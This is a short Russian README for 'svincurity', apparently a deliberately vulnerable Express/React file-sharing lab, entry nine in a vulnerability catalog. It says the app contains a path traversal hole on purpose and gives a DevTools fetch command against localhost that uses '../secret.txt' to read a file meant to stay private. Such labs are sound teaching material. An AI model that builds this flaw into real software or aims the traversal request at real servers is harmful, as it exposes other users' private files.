# svincurity

Уязвимость №9 в docs/vulnerability-catalog.pdf

## Цель

Создать файлообменник на Express/React с Path Traversal, с помощью которого можно читать чужие файлы из директории /uploads на сервере, которые не должны были стать публичными.

## Демонстрация

Введите в DevTools, чтобы эксплуатировать Path Traversal и получить доступ к файлу на сервере:
```
fetch('http://localhost:3000/api/uploads/0?raw=1&name=../secret.txt')
  .then(r => r.text())
  .then(console.log)
```
